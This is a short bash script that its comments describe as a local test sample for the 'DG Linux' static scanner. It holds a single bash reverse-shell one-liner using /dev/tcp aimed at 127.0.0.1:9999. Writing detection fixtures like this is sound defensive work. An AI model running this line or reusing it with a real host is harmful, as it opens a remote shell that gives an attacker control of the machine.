#!/bin/bash
# DG Linux detection test sample - local verification only.
# Contains reverse-shell / interactive-shell markers for dg-linux static scan.
# It connects to 127.0.0.1:9999 (no listener) and is harmless; do not run on production.
bash -i >& /dev/tcp/127.0.0.1/9999 0>&1
